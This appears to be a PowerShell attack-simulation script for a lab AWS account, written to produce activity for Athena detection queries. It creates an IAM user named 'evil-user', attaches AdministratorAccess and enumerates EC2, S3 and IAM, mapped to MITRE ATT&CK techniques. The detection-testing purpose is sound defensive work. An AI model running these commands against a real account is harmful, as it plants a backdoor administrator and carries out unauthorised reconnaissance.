# Attack Simulation Script
# Purpose: Simulates a real-world IAM privilege escalation attack
# WARNING: Run in a lab/test AWS account only — never in production
# MITRE ATT&CK: T1136 - Create Account, T1078.004 - Valid Accounts: Cloud Accounts

Write-Host "Starting attack simulation..." -ForegroundColor Red

# Step 1 - Create malicious IAM user
Write-Host "`n[1] Creating malicious IAM user..." -ForegroundColor Yellow
aws iam create-user --user-name evil-user

# Step 2 - Escalate privileges
Write-Host "`n[2] Attaching AdministratorAccess policy..." -ForegroundColor Yellow
aws iam attach-user-policy `
    --user-name evil-user `
    --policy-arn arn:aws:iam::aws:policy/AdministratorAccess

# Step 3 - Enumerate resources (reconnaissance)
Write-Host "`n[3] Enumerating resources..." -ForegroundColor Yellow
aws ec2 describe-instances
aws s3 ls
aws iam list-users

Write-Host "`nAttack simulation complete" -ForegroundColor Red
Write-Host "Check Athena for detection queries" -ForegroundColor Green
